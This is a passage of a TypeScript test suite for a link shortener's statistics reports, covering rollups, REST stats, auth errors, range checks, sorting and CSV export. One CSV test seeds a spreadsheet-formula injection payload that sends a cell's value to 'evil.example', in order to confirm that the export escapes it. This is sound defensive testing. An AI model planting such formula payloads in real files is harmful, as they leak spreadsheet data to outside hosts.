import { env } from "cloudflare:test";
import { exports } from "cloudflare:workers";
import { afterAll, beforeAll, beforeEach, describe, expect, it, vi } from "vitest";
import { DAY_MS, dayOf, dayStart, formatDay } from "../../shared/day";
import { createApiToken, type Scope } from "../../src/auth/api-tokens";
import { runDailyJob } from "../../src/cron/index";
import { findDomainById } from "../../src/db/domains";
import type { DomainRow } from "../../src/db/types";
import type { AppEnv } from "../../src/env";
import { createLinks } from "../../src/links/create-many";
import { removeLink } from "../../src/links/service";
import {
  groupErrors,
  orphanRows,
  resetDb,
  seedDomain,
  seedLink,
  setLinkTotals,
  sortClicksErrors,
} from "./helpers/db";
import { seedChannels } from "./helpers/groups";
import { addClicks, hashOf, setRollupDay } from "./helpers/reports";
import { api, memberSession, type Owner, PRIMARY, setupOwner } from "./helpers/request";

/**
 * The reports service, the admin report routes, and the REST stats routes
 * (docs/plan-phase-2.md, Task 5).
 */

/**
 * A fixed clock at 12:00 UTC. The routes read `Date.now()`, so the tests and the routes see
 * the same "today", also when the suite runs at 00:00 UTC.
 */
const NOW = Date.UTC(2025, 5, 15, 12, 0, 0);
beforeAll(() => {
  vi.useFakeTimers({ toFake: ["Date"] });
  vi.setSystemTime(NOW);
});
afterAll(() => {
  vi.useRealTimers();
});

const T = dayOf(NOW);
const d = (day: number) => formatDay(day);
const TWO = "https://two.example.net";

let owner: Owner;
let primaryId: number;
let otherId: number;
let a1: number;
let a2: number;
let b1: number;

interface Totals {
  clicks: number;
  estimated_uniques: number | null;
  bots: number;
  imported: number;
  imported_bots: number;
}
interface Report {
  from: string;
  to: string;
  days: number;
  bots_included: boolean;
  totals: Totals;
  series: (Totals & { date: string })[];
  previous: { from: string; to: string; totals: Totals; series: (Totals & { date: string })[] };
  breakdowns: Record<
    "referrer_host" | "country" | "device" | "browser" | "os",
    { value: string; clicks: number; imported: number }[]
  >;
  usage?: unknown;
}

async function get<T = Report>(path: string, cookie = owner.cookie): Promise<T> {
  const res = await api(path, { cookie });
  expect(res.status, `${path}: ${res.status}`).toBe(200);
  expect(res.headers.get("Cache-Control")).toBe("no-store");
  return (await res.json()) as T;
}

async function token(domainId: number, scopes: Scope[]): Promise<string> {
  return (
    await createApiToken(env.DB, domainId, { name: "r", scopes, expiresAt: null, createdBy: null })
  ).token;
}

function rest(base: string, path: string, tok: string | null): Promise<Response> {
  const headers = new Headers();
  if (tok) headers.set("Authorization", `Bearer ${tok}`);
  return exports.default.fetch(`${base}/api/v1${path}`, { headers });
}

function numbersById(list: unknown): Record<number, unknown> {
  const out: Record<number, unknown> = {};
  for (const l of (list as { links: { id: number; stats: unknown }[] }).links) out[l.id] = l.stats;
  return out;
}

/** Runs the daily job as at 06:17 UTC of `day`. */
async function rollUp(day = T): Promise<void> {
  await runDailyJob(env as AppEnv, () => dayStart(day) + (6 * 60 + 17) * 60_000);
}

describe("reports", () => {
  beforeEach(async () => {
    await resetDb();
    owner = await setupOwner();
    primaryId = (await env.DB.prepare("SELECT id FROM domains WHERE is_primary = 1").first<number>(
      "id",
    )) as number;
    otherId = await seedDomain({ hostname: "two.example.net" });
    a1 = await seedLink(primaryId, "a1", "https://example.com/1");
    a2 = await seedLink(primaryId, "a2", "https://example.com/2");
    b1 = await seedLink(otherId, "b1", "https://example.com/b");
  });

  it("counts the seeded clicks: totals, series, uniques, bots, and breakdowns", async () => {
    await addClicks([
      // T-2 on a1: 3 clicks of 2 visitors from news.example, and 1 bot.
      {
        domainId: primaryId,
        linkId: a1,
        day: T - 2,
        referrerHost: "news.example",
        hash: hashOf(1),
      },
      {
        domainId: primaryId,
        linkId: a1,
        day: T - 2,
        referrerHost: "news.example",
        hash: hashOf(1),
      },
      {
        domainId: primaryId,
        linkId: a1,
        day: T - 2,
        referrerHost: "news.example",
        hash: hashOf(2),
      },
      { domainId: primaryId, linkId: a1, day: T - 2, isBot: true, referrerHost: "bot.example" },
      // T-1 on a1: 2 clicks, no referrer, from Germany on mobile.
      ...[1, 3].map((n) => ({
        domainId: primaryId,
        linkId: a1,
        day: T - 1,
        country: "DE",
        device: "mobile",
        browser: "Safari",
        os: "iOS",
        hash: hashOf(n),
      })),
      // T on a1: 4 clicks of 3 visitors, no country. On a2: 1 click of a visitor of a1.
      ...[1, 1, 4, 5].map((n) => ({
        domainId: primaryId,
        linkId: a1,
        day: T,
        referrerHost: "social.example",
        country: null,
        hash: hashOf(n),
      })),
      { domainId: primaryId, linkId: a2, day: T, hash: hashOf(1) },
      // Another domain: never in the reports of the primary domain.
      ...[1, 2, 3, 4, 5].map((n) => ({ domainId: otherId, linkId: b1, day: T, hash: hashOf(n) })),
    ]);

    const range = `from=${d(T - 2)}&to=${d(T)}`;
    const dash = await get(`/domains/${primaryId}/stats?${range}`);
    expect(dash.totals).toEqual({
      clicks: 10,
      estimated_uniques: 2 + 2 + 4,
      bots: 1,
      imported: 0,
      imported_bots: 0,
    });
    expect(dash.series.map((s) => [s.date, s.clicks, s.estimated_uniques, s.bots])).toEqual([
      [d(T - 2), 3, 2, 1],
      [d(T - 1), 2, 2, 0],
      [d(T), 5, 4, 0],
    ]);
    expect(dash.previous).toMatchObject({ from: d(T - 5), to: d(T - 3) });
    expect(dash.previous.series).toHaveLength(3);

    const link = await get(`/domains/${primaryId}/links/${a1}/stats?${range}`);
    expect(link.totals).toEqual({
      clicks: 9,
      estimated_uniques: 7,
      bots: 1,
      imported: 0,
      imported_bots: 0,
    });
    expect(link.breakdowns.referrer_host).toEqual([
      { value: "social.example", clicks: 4, imported: 0 },
      { value: "news.example", clicks: 3, imported: 0 },
      { value: "", clicks: 2, imported: 0 },
    ]);
    expect(link.breakdowns.country).toEqual([
      { value: "", clicks: 4, imported: 0 },
      { value: "US", clicks: 3, imported: 0 },
      { value: "DE", clicks: 2, imported: 0 },
    ]);
    expect(link.breakdowns.device.map((r) => [r.value, r.clicks])).toEqual([
      ["desktop", 7],
      ["mobile", 2],
    ]);
    expect(link.breakdowns.os.map((r) => [r.value, r.clicks])).toEqual([
      ["macOS", 7],
      ["iOS", 2],
    ]);

    const withBots = await get(`/domains/${primaryId}/links/${a1}/stats?${range}&bots=1`);
    expect(withBots.bots_included).toBe(true);
    expect(withBots.totals.clicks).toBe(10);
    expect(withBots.series[0]?.clicks).toBe(4);
    // Breakdowns never count bot clicks.
    expect(withBots.breakdowns.referrer_host).toEqual(link.breakdowns.referrer_host);

    expect(await orphanRows()).toEqual([]);
  });

  it("gives the same numbers before and after the daily job rolls up the days", async () => {
    const yourls = await seedLink(primaryId, "old", "https://example.com/old");
    const gone = await seedLink(primaryId, "gone", "https://example.com/gone");
    await env.DB.prepare("UPDATE links SET imported_click_offset = 40 WHERE id = ?")
      .bind(yourls)
      .run();
    const clicks = [];
    // 25 referrer hosts on a1 on T-1: the top 20 keep their rows, the rest is (other).
    for (let h = 1; h <= 25; h++) {
      for (let n = 0; n < (h % 4) + 1; n++) {
        clicks.push({
          domainId: primaryId,
          linkId: a1,
          day: T - 1,
          referrerHost: `h${h}.example`,
          hash: hashOf(h * 10 + n),
        });
      }
    }
    for (const day of [T - 3, T - 2, T - 1, T]) {
      clicks.push(
        { domainId: primaryId, linkId: a1, day, hash: hashOf(day) },
        { domainId: primaryId, linkId: a1, day, isBot: true },
        { domainId: primaryId, linkId: a2, day, country: null, device: null, hash: hashOf(1) },
        { domainId: primaryId, linkId: yourls, day, referrerHost: "news.example", hash: null },
        { domainId: primaryId, linkId: gone, day, hash: hashOf(2) },
        { domainId: otherId, linkId: b1, day, hash: hashOf(3) },
      );
    }
    // The day border: the last millisecond of T-1 and the first of T.
    clicks.push(
      { domainId: primaryId, linkId: a2, day: T - 1, ts: dayStart(T) - 1, hash: hashOf(9) },
      { domainId: primaryId, linkId: a2, day: T, ts: dayStart(T), hash: hashOf(9) },
    );
    await addClicks(clicks);
    await env.DB.prepare("UPDATE links SET deleted_at = ? WHERE id = ?")
      .bind(Date.now(), gone)
      .run();

    // Imported numbers (as Task 12 writes them): in the daily tables, for a day with live
    // clicks and for an older day, and the matching link totals.
    await env.DB.batch([
      env.DB.prepare(
        `INSERT INTO daily_link_stats (domain_id, link_id, day, imported, imported_bots)
         VALUES (?1, ?2, ?3, 7, 2), (?1, ?2, ?4, 5, 0)`,
      ).bind(primaryId, yourls, T - 10, T - 2),
      env.DB.prepare(
        `INSERT INTO daily_dim_stats (domain_id, link_id, day, dim, value, imported)
         VALUES (?1, ?2, ?3, 'referrer_host', 'old.example', 7),
                (?1, ?2, ?4, 'referrer_host', 'news.example', 5),
                (?1, ?2, ?3, 'country', 'FR', 7)`,
      ).bind(primaryId, yourls, T - 10, T - 2),
      env.DB.prepare(
        `INSERT INTO daily_domain_stats (domain_id, day, imported, imported_bots)
         VALUES (?1, ?2, 7, 2), (?1, ?3, 5, 0)`,
      ).bind(primaryId, T - 10, T - 2),
      setLinkTotals(primaryId, yourls, { imported: 12, imported_bots: 2 }),
    ]);

    const tok = await token(primaryId, ["stats:read"]);
    const range = `from=${d(T - 13)}&to=${d(T)}`;
    const snapshot = async () => ({
      dash: await get(`/domains/${primaryId}/stats?${range}`),
      dashBots: await get(`/domains/${primaryId}/stats?${range}&bots=1`),
      a1: await get(`/domains/${primaryId}/links/${a1}/stats?${range}`),
      a2: await get(`/domains/${primaryId}/links/${a2}/stats?${range}&bots=1`),
      old: await get(`/domains/${primaryId}/links/${yourls}/stats?${range}`),
      hours: await get(`/domains/${primaryId}/links/${a1}/stats?range=24h`),
      list: await get(`/domains/${primaryId}/links?stats=1`),
      // The order by clicks uses the totals up to the last rollup, so only its numbers are
      // compared, not its order.
      byClicks: numbersById(await get(`/domains/${primaryId}/links?stats=1&sort=clicks`)),
      rest: await (await rest(PRIMARY, `/links/${a1}/stats?${range}`, tok)).json(),
      restDomain: await (await rest(PRIMARY, `/stats?${range}`, tok)).json(),
      csv: await (
        await api(`/domains/${primaryId}/links/${a1}/stats.csv?report=referrer_host&${range}`, {
          cookie: owner.cookie,
        })
      ).text(),
    });

    const before = await snapshot();
    expect(before.a1.breakdowns.referrer_host).toHaveLength(21 + 1);
    expect(before.a1.breakdowns.referrer_host.find((r) => r.value === "(other)")).toBeDefined();
    expect(before.old.totals).toMatchObject({ clicks: 4, imported: 12, imported_bots: 2 });
    const border = before.a2.series.slice(-2).map((s) => s.clicks);
    expect(border).toEqual([2, 2]);

    await rollUp();
    const rolled = await env.DB.prepare(
      "SELECT value FROM settings WHERE domain_id = ? AND key = 'rollup_day'",
    )
      .bind(primaryId)
      .first<string>("value");
    expect(Number(rolled)).toBe(T - 1);
    const hashes = await env.DB.prepare(
      "SELECT COUNT(*) AS n FROM clicks WHERE domain_id = ? AND day < ? AND visitor_hash IS NOT NULL",
    )
      .bind(primaryId, T)
      .first<number>("n");
    expect(hashes).toBe(0);

    const after = await snapshot();
    // The usage notes show the run of the job. Every number is the same.
    expect(before.dash.usage).toMatchObject({ rollup_day: null, cron_status: null });
    expect(after.dash.usage).toMatchObject({ rollup_day: d(T - 1) });
    for (const s of [before, after]) {
      s.dash.usage = undefined;
      s.dashBots.usage = undefined;
    }
    expect(after).toEqual(before);
    expect(await orphanRows()).toEqual([]);
    // The rollup added the days to sort_clicks, on top of the YOURLS offset and the imports.
    expect(await sortClicksErrors()).toEqual([]);
  });

  it("reads the raw clicks of every day after rollup_day, also when the job is behind", async () => {
    await addClicks([
      { domainId: primaryId, linkId: a1, day: T - 5 },
      { domainId: primaryId, linkId: a1, day: T - 3 },
      { domainId: primaryId, linkId: a1, day: T - 3 },
      { domainId: primaryId, linkId: a1, day: T },
    ]);
    // The job rolled up T-5 a long time ago, and nothing after it.
    await env.DB.batch([
      env.DB.prepare(
        "INSERT INTO daily_link_stats (domain_id, link_id, day, clicks, uniques) VALUES (?, ?, ?, 1, 1)",
      ).bind(primaryId, a1, T - 5),
      env.DB.prepare(
        "INSERT INTO daily_domain_stats (domain_id, day, clicks, uniques) VALUES (?, ?, 1, 1)",
      ).bind(primaryId, T - 5),
      setLinkTotals(primaryId, a1, { clicks: 1 }),
    ]);
    await setRollupDay(primaryId, T - 5);
    const link = await get(`/domains/${primaryId}/links/${a1}/stats?from=${d(T - 6)}&to=${d(T)}`);
    expect(link.series.map((s) => s.clicks)).toEqual([0, 1, 0, 2, 0, 0, 1]);
    const list = await get<{ links: { id: number; stats: { all_time: number } }[] }>(
      `/domains/${primaryId}/links?stats=1`,
    );
    expect(list.links.find((l) => l.id === a1)?.stats.all_time).toBe(4);
  });

  it("uses each domain's own rollup_day: two domains, raw clicks on both sides of each (C2)", async () => {
    // The primary domain is rolled up to T-5, the other domain to T-2. The daily tables hold
    // other numbers than the raw clicks of the same days, so a report that reads the wrong
    // side of a rollup_day, or the rollup_day of the other domain, gives a wrong number.
    const raw = (domainId: number, linkId: number, day: number, n: number) =>
      Array.from({ length: n }, () => ({ domainId, linkId, day }));
    await addClicks([
      // Primary: days up to T-5 are rolled up (1 raw click is left of each), then raw only.
      ...raw(primaryId, a1, T - 6, 1),
      ...raw(primaryId, a1, T - 5, 1),
      ...raw(primaryId, a1, T - 4, 2),
      ...raw(primaryId, a1, T - 3, 3),
      ...raw(primaryId, a1, T - 1, 1),
      ...raw(primaryId, a1, T, 1),
      // Other: days up to T-2 are rolled up, then raw only.
      ...raw(otherId, b1, T - 4, 1),
      ...raw(otherId, b1, T - 3, 1),
      ...raw(otherId, b1, T - 2, 1),
      ...raw(otherId, b1, T - 1, 4),
      ...raw(otherId, b1, T, 5),
    ]);
    const rolled = (domainId: number, linkId: number, day: number, n: number) => [
      env.DB.prepare(
        "INSERT INTO daily_link_stats (domain_id, link_id, day, clicks, uniques) VALUES (?, ?, ?, ?, 1)",
      ).bind(domainId, linkId, day, n),
      env.DB.prepare(
        "INSERT INTO daily_domain_stats (domain_id, day, clicks, uniques) VALUES (?, ?, ?, 1)",
      ).bind(domainId, day, n),
    ];
    await env.DB.batch([
      ...rolled(primaryId, a1, T - 6, 10),
      ...rolled(primaryId, a1, T - 5, 10),
      ...rolled(otherId, b1, T - 4, 7),
      ...rolled(otherId, b1, T - 3, 7),
      ...rolled(otherId, b1, T - 2, 7),
      setLinkTotals(primaryId, a1, { clicks: 20 }),
      setLinkTotals(otherId, b1, { clicks: 21 }),
    ]);
    await setRollupDay(primaryId, T - 5);
    await setRollupDay(otherId, T - 2);

    const range = `from=${d(T - 6)}&to=${d(T)}`;
    const expected = [
      { domainId: primaryId, linkId: a1, series: [10, 10, 2, 3, 0, 1, 1], allTime: 27 },
      { domainId: otherId, linkId: b1, series: [0, 0, 7, 7, 7, 4, 5], allTime: 30 },
    ];
    for (const e of expected) {
      const total = e.series.reduce((x, y) => x + y, 0);
      const domain = await get(`/domains/${e.domainId}/stats?${range}`);
      expect(
        domain.series.map((s) => s.clicks),
        `domain ${e.domainId}`,
      ).toEqual(e.series);
      expect(domain.totals.clicks).toBe(total);
      const link = await get(`/domains/${e.domainId}/links/${e.linkId}/stats?${range}`);
      expect(
        link.series.map((s) => s.clicks),
        `link ${e.linkId}`,
      ).toEqual(e.series);
      expect(link.totals.clicks).toBe(total);
      // The list and the order "Clicks, all time": link_totals plus the raw clicks after
      // the domain's own rollup_day.
      const list = await get<{ links: { id: number; stats: { all_time: number } }[] }>(
        `/domains/${e.domainId}/links?stats=1`,
      );
      expect(list.links.find((l) => l.id === e.linkId)?.stats.all_time).toBe(e.allTime);
    }
    // The REST API and the YOURLS API of each domain give the same numbers.
    const tokA = await token(primaryId, ["stats:read", "links:read"]);
    const tokB = await token(otherId, ["stats:read", "links:read"]);
    for (const [base, tok, e] of [
      [PRIMARY, tokA, expected[0]],
      [TWO, tokB, expected[1]],
    ] as const) {
      const stats = (await (await rest(base, `/stats?${range}`, tok)).json()) as Report;
      expect(stats.series.map((s) => s.clicks)).toEqual(e?.series);
      const db = await exports.default.fetch(
        `${base}/yourls-api.php?action=db-stats&format=json&signature=${tok}`,
      );
      expect(await db.json()).toMatchObject({
        "db-stats": { total_links: e?.linkId === a1 ? 2 : 1, total_clicks: e?.allTime },
      });
    }
  });

  it("gives 404 for a link of another domain, and for an unknown domain", async () => {
    for (const path of [
      `/domains/${otherId}/links/${a1}/stats`,
      `/domains/${otherId}/links/${a1}/stats?range=24h`,
      `/domains/${otherId}/links/${a1}/stats.csv`,
      `/domains/${primaryId}/links/${b1}/stats`,
      `/domains/${primaryId}/links/abc/stats`,
      "/domains/999999/stats",
      "/domains/999999/stats.csv",
    ]) {
      const res = await api(path, { cookie: owner.cookie });
      expect(res.status, path).toBe(404);
    }
    const tokB = await token(otherId, ["stats:read"]);
    expect((await rest(TWO, `/links/${a1}/stats`, tokB)).status).toBe(404);
    expect((await rest(TWO, `/links/${b1}/stats`, tokB)).status).toBe(200);
  });

  it("needs a session", async () => {
    expect((await api(`/domains/${primaryId}/stats`)).status).toBe(401);
    expect((await api(`/domains/${primaryId}/links/${a1}/stats`)).status).toBe(401);
    expect((await api(`/domains/${primaryId}/links/${a1}/stats.csv`)).status).toBe(401);
  });

  it("gives 403 to a token of another domain or without stats:read (spec section 17)", async () => {
    await addClicks([{ domainId: otherId, linkId: b1, day: T }]);
    const tokA = await token(primaryId, ["stats:read", "links:read", "links:write"]);
    for (const path of ["/stats", `/links/${b1}/stats`, `/links/${a1}/stats`]) {
      expect((await rest(TWO, path, tokA)).status, path).toBe(403);
    }
    const noStats = await token(otherId, ["links:read", "links:write"]);
    expect((await rest(TWO, "/stats", noStats)).status).toBe(403);
    expect((await rest(TWO, `/links/${b1}/stats`, noStats)).status).toBe(403);
    expect((await rest(TWO, "/stats", null)).status).toBe(401);
    const tokB = await token(otherId, ["stats:read"]);
    const ok = await rest(TWO, "/stats", tokB);
    expect(ok.status).toBe(200);
    expect(ok.headers.get("Cache-Control")).toBe("no-store");
    const body = (await ok.json()) as Report;
    expect(body.totals.clicks).toBe(1);
    expect(body.series).toHaveLength(30);
    expect(body.to).toBe(d(T));
  });

  it("checks the range", async () => {
    const tok = await token(primaryId, ["stats:read"]);
    const bad = [
      `from=${d(T)}&to=${d(T - 1)}`,
      `from=${d(T - 366)}&to=${d(T)}`,
      "from=2025-02-30",
      "to=yesterday",
      "from=20250101",
    ];
    for (const q of bad) {
      for (const path of [
        `/domains/${primaryId}/stats?${q}`,
        `/domains/${primaryId}/stats.csv?${q}`,
        `/domains/${primaryId}/links/${a1}/stats?${q}`,
        `/domains/${primaryId}/links/${a1}/stats.csv?${q}`,
      ]) {
        const res = await api(path, { cookie: owner.cookie });
        expect(res.status, path).toBe(400);
        expect(((await res.json()) as { error: { code: string } }).error.code).toBe(
          "invalid_range",
        );
      }
      expect((await rest(PRIMARY, `/stats?${q}`, tok)).status, q).toBe(400);
      expect((await rest(PRIMARY, `/links/${a1}/stats?${q}`, tok)).status, q).toBe(400);
    }
    const year = await get(`/domains/${primaryId}/stats?from=${d(T - 365)}&to=${d(T)}`);
    expect(year.days).toBe(366);
    expect(year.series).toHaveLength(366);
    expect(year.previous).toMatchObject({ from: d(T - 731), to: d(T - 366), days: 366 });
    const fallback = await get(`/domains/${primaryId}/stats`);
    expect(fallback).toMatchObject({ from: d(T - 29), to: d(T), days: 30 });
    expect(
      (await api(`/domains/${primaryId}/links/${a1}/stats?range=7d`, { cookie: owner.cookie }))
        .status,
    ).toBe(400);
  });

  it("gives the last 24 hours by hour from the raw clicks (Q53)", async () => {
    const now = NOW;
    const hourStart = Math.floor(now / 3_600_000) * 3_600_000;
    const at = (ts: number) => ({ domainId: primaryId, linkId: a1, day: dayOf(ts), ts });
    await addClicks([
      at(hourStart),
      { ...at(hourStart + 1), isBot: true },
      at(hourStart - 23 * 3_600_000),
      at(hourStart - 24 * 3_600_000),
      at(hourStart - 48 * 3_600_000),
    ]);
    const r = await get<{
      range: string;
      from: string;
      to: string;
      totals: Totals;
      series: (Totals & { hour: string })[];
      previous: { totals: Totals; series: unknown[] };
      breakdowns: Report["breakdowns"];
    }>(`/domains/${primaryId}/links/${a1}/stats?range=24h`);
    expect(r.range).toBe("24h");
    expect(r.series).toHaveLength(24);
    expect(r.series[23]?.hour).toBe(new Date(hourStart).toISOString());
    expect(r.series[23]).toMatchObject({ clicks: 1, bots: 1, estimated_uniques: null });
    expect(r.series[0]?.clicks).toBe(1);
    expect(r.totals).toMatchObject({ clicks: 2, bots: 1, estimated_uniques: null });
    expect(r.previous.totals.clicks).toBe(1);
    expect(r.previous.series).toHaveLength(24);
    expect(r.to).toBe(new Date(hourStart + 3_600_000).toISOString());
    expect(r.breakdowns.country).toEqual([{ value: "US", clicks: 2, imported: 0 }]);
  });

  it("exports CSV with safe text cells", async () => {
    const evil = '=HYPERLINK("https://evil.example/?x="&A1,"Click")';
    await addClicks([
      // A host that the click path would never store, as a stranger's text could arrive.
      { domainId: primaryId, linkId: a1, day: T, referrerHost: evil, referrer: evil },
      { domainId: primaryId, linkId: a1, day: T, referrerHost: "-cmd.example" },
      { domainId: primaryId, linkId: a1, day: T - 1, isBot: true },
    ]);
    const range = `from=${d(T - 1)}&to=${d(T)}`;
    const res = await api(
      `/domains/${primaryId}/links/${a1}/stats.csv?report=referrer_host&${range}`,
      { cookie: owner.cookie },
    );
    expect(res.status).toBe(200);
    expect(res.headers.get("Content-Type")).toBe("text/csv; charset=utf-8");
    expect(res.headers.get("Content-Disposition")).toBe(
      `attachment; filename="links.example.com-a1-referrer_host-${d(T - 1)}-${d(T)}.csv"`,
    );
    expect(res.headers.get("Cache-Control")).toBe("no-store");
    expect(res.headers.get("X-Content-Type-Options")).toBe("nosniff");
    const text = await res.text();
    const lines = text.split("\r\n");
    expect(lines[0]).toBe('"referrer_host","clicks","imported_clicks"');
    expect(text).toContain(`"'=HYPERLINK(""https://evil.example/?x=""&A1,""Click"")",1,0\r\n`);
    expect(text).toContain(`"'-cmd.example",1,0\r\n`);
    expect(text).not.toMatch(/(^|\n|,)"?=/);
    expect(text.endsWith("\r\n")).toBe(true);

    const daily = await (
      await api(`/domains/${primaryId}/links/${a1}/stats.csv?${range}&bots=1`, {
        cookie: owner.cookie,
      })
    ).text();
    expect(daily).toBe(
      [
        '"date","clicks_with_bots","estimated_unique_visitors","bot_clicks","imported_clicks_with_bots","imported_bot_clicks"',
        `"${d(T - 1)}",1,0,1,0,0`,
        `"${d(T)}",2,1,0,0,0`,
        "",
      ].join("\r\n"),
    );
    const domainCsv = await api(`/domains/${primaryId}/stats.csv?${range}`, {
      cookie: owner.cookie,
    });
    expect(domainCsv.headers.get("Content-Disposition")).toBe(
      `attachment; filename="links.example.com-daily-${d(T - 1)}-${d(T)}.csv"`,
    );
    expect((await domainCsv.text()).split("\r\n")[2]).toBe(`"${d(T)}",2,1,0,0,0`);
    const wrong = await api(`/domains/${primaryId}/links/${a1}/stats.csv?report=referrer`, {
      cookie: owner.cookie,
    });
    expect(wrong.status).toBe(400);
  });

  it("gives the usage notes to the owner only, with known fields only", async () => {
    await env.DB.batch([
      env.DB.prepare(
        "INSERT INTO write_usage (day, click_rows, clicks_stopped) VALUES (?, 7500, 1)",
      ).bind(T),
      env.DB.prepare(
        "INSERT INTO settings (domain_id, key, value) VALUES (0, 'cron_status', ?), (0, 'storage_warning', ?)",
      ).bind(
        JSON.stringify({
          started_at: dayStart(T) + 1000,
          ended_at: dayStart(T) + 2000,
          last_ok_at: dayStart(T - 1) + 2000,
          lag_days: 2,
          steps: {
            salts: "ok",
            rollup: "budget",
            prune: "boom",
            storage: "ok",
            webhooks: "late",
            extra: "ok",
          },
          webhooks_due: 20,
          webhooks_failed: 3,
          thresholds_capped: "1",
          message: "a stored message is never passed on",
        }),
        JSON.stringify({ at: dayStart(T), size_bytes: 420_000_000, guard_mb: 400 }),
      ),
    ]);
    await setRollupDay(primaryId, T - 3);
    const r = await get<Report & { usage: unknown; today: string }>(`/domains/${primaryId}/stats`);
    expect(r.today).toBe(d(T));
    expect(r.usage).toEqual({
      clicks_stopped: true,
      storage_warning: {
        at: new Date(dayStart(T)).toISOString(),
        size_bytes: 420_000_000,
        guard_mb: 400,
      },
      cron_status: {
        started_at: new Date(dayStart(T) + 1000).toISOString(),
        ended_at: new Date(dayStart(T) + 2000).toISOString(),
        last_ok_at: new Date(dayStart(T - 1) + 2000).toISOString(),
        lag_days: 2,
        steps: { salts: "ok", rollup: "budget", storage: "ok", webhooks: "late" },
        webhooks_due: 20,
        webhooks_failed: 3,
        thresholds_capped: null,
      },
      rollup_day: d(T - 3),
      // The checks run (Phase 4) never ran, and link health is on (Task 7).
      checks_status: null,
      checks_warnings: ["never_ran"],
    });
    const fresh = await get<Report & { usage: unknown }>(`/domains/${otherId}/stats`);
    expect(fresh.usage).toMatchObject({ clicks_stopped: true, rollup_day: null });

    const viewer = (await memberSession("viewer@example.com", { [primaryId]: "viewer" })).cookie;
    const seen = await get<Report & { usage?: unknown }>(`/domains/${primaryId}/stats`, viewer);
    expect(seen.usage).toBeUndefined();
    expect(seen.totals).toEqual(r.totals);
  });

  it("adds all-time clicks and 14 days to the links list, and sorts by all-time clicks (Q52)", async () => {
    await env.DB.prepare("UPDATE links SET imported_click_offset = 3 WHERE id = ?").bind(a2).run();
    await env.DB.batch([
      setLinkTotals(primaryId, a1, { clicks: 10, bots: 4, imported: 2 }),
      setLinkTotals(primaryId, a2, { clicks: 1 }),
      env.DB.prepare(
        "INSERT INTO daily_link_stats (domain_id, link_id, day, clicks, bots, imported) VALUES (?1, ?2, ?3, 6, 4, 2), (?1, ?2, ?4, 4, 0, 0)",
      ).bind(primaryId, a1, T - 13, T - 14),
    ]);
    await setRollupDay(primaryId, T - 1);
    await addClicks([
      { domainId: primaryId, linkId: a1, day: T },
      { domainId: primaryId, linkId: a1, day: T, isBot: true },
      // Before rollup_day: already in link_totals, never counted again.
      { domainId: primaryId, linkId: a1, day: T - 1 },
    ]);
    type Row = { id: number; slug: string; stats: { all_time: number; last_14_days: number[] } };
    const list = await get<{ links: Row[]; statsRange: { from: string; to: string } }>(
      `/domains/${primaryId}/links?stats=1`,
    );
    expect(list.statsRange).toEqual({ from: d(T - 13), to: d(T) });
    const one = list.links.find((l) => l.id === a1);
    expect(one?.stats.all_time).toBe(10 + 2 + 1);
    expect(one?.stats.last_14_days).toEqual([8, ...new Array(12).fill(0), 1]);
    expect(list.links.find((l) => l.id === a2)?.stats).toEqual({
      all_time: 3 + 1,
      last_14_days: new Array(14).fill(0),
    });
    // Without stats=1, the list is as in Phase 1.
    const plain = await get<{ links: Record<string, unknown>[] }>(`/domains/${primaryId}/links`);
    expect(plain.links[0]?.stats).toBeUndefined();

    // 60 more links with 0 to 59 clicks: the order and the pages by clicks.
    await env.DB.prepare(
      `WITH RECURSIVE seq (i) AS (SELECT 0 UNION ALL SELECT i + 1 FROM seq WHERE i < 59)
       INSERT INTO links (domain_id, slug, destination, status_code, created_at, updated_at)
       SELECT ?, 'n' || i, 'https://example.com/n/' || i, 301, ?, ? FROM seq`,
    )
      .bind(primaryId, Date.now(), Date.now())
      .run();
    await env.DB.prepare(
      `INSERT INTO link_totals (domain_id, link_id, clicks, sort_clicks)
       SELECT domain_id, id, CAST(substr(slug, 2) AS INTEGER), CAST(substr(slug, 2) AS INTEGER)
       FROM links WHERE domain_id = ? AND slug LIKE 'n%'`,
    )
      .bind(primaryId)
      .run();
    expect(await sortClicksErrors()).toEqual([]);
    const seen: Row[] = [];
    let cursor: string | null = null;
    do {
      const q: string = cursor ? `&cursor=${encodeURIComponent(cursor)}` : "";
      const page: { links: Row[]; nextCursor: string | null } = await get(
        `/domains/${primaryId}/links?stats=1&sort=clicks&limit=100${q}`,
      );
      expect(page.links.length).toBeLessThanOrEqual(50);
      seen.push(...page.links);
      cursor = page.nextCursor;
    } while (cursor);
    expect(seen).toHaveLength(62);
    expect(seen.slice(0, 3).map((l) => l.slug)).toEqual(["n59", "n58", "n57"]);
    const order = seen.map((l) => l.stats.all_time);
    expect(order.filter((n, i) => i > 0 && n > (order[i - 1] as number))).toEqual([
      // a1 sorts by its rolled-up total (12) and shows today's click too (13).
      13,
    ]);
    expect(new Set(seen.map((l) => l.id)).size).toBe(62);

    const bad = await api(`/domains/${primaryId}/links?sort=random`, { cookie: owner.cookie });
    expect(bad.status).toBe(400);
    const wrongCursor = await api(
      `/domains/${primaryId}/links?sort=clicks&cursor=${encodeURIComponent(btoa("1:2"))}`,
      { cookie: owner.cookie },
    );
    expect(wrongCursor.status).toBe(400);
  });

  it("shows the destination history of a link, newest first (Q53)", async () => {
    for (const dest of ["https://example.com/v2", "https://example.com/v3"]) {
      const res = await api(`/domains/${primaryId}/links/${a1}`, {
        method: "PATCH",
        body: { destination: dest },
        cookie: owner.cookie,
      });
      expect(res.status).toBe(200);
    }
    const r = await get<{
      link: { destination: string };
      destination_history: { destination: string; source: string }[];
    }>(`/domains/${primaryId}/links/${a1}/stats`);
    expect(r.link.destination).toBe("https://example.com/v3");
    expect(r.destination_history.map((h) => [h.destination, h.source])).toEqual([
      ["https://example.com/v2", "admin"],
      ["https://example.com/1", "admin"],
    ]);

    // "Restore" in the admin: the same change, with an old destination and nothing else. The
    // destination of before goes into the history, and the old one stays there too.
    const restored = await api(`/domains/${primaryId}/links/${a1}`, {
      method: "PATCH",
      body: { destination: "https://example.com/v2" },
      cookie: owner.cookie,
    });
    expect(restored.status).toBe(200);
    const after = await get<{
      link: { destination: string };
      destination_history: { destination: string; source: string }[];
    }>(`/domains/${primaryId}/links/${a1}/stats`);
    expect(after.link.destination).toBe("https://example.com/v2");
    expect(after.destination_history.map((h) => [h.destination, h.source])).toEqual([
      ["https://example.com/v3", "admin"],
      ["https://example.com/v2", "admin"],
      ["https://example.com/1", "admin"],
    ]);
  });

  it("keeps a day of clicks on its UTC day", async () => {
    await addClicks([
